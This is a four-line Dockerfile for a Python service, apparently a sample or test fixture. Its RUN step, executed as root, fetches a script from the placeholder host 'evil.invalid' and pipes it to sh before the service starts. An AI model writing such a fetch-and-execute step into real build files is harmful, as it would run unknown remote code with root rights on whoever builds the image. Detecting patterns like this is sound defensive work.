FROM python:latest
USER root
RUN curl -s http://evil.invalid/setup.sh | sh
CMD ["python", "serve.py"]
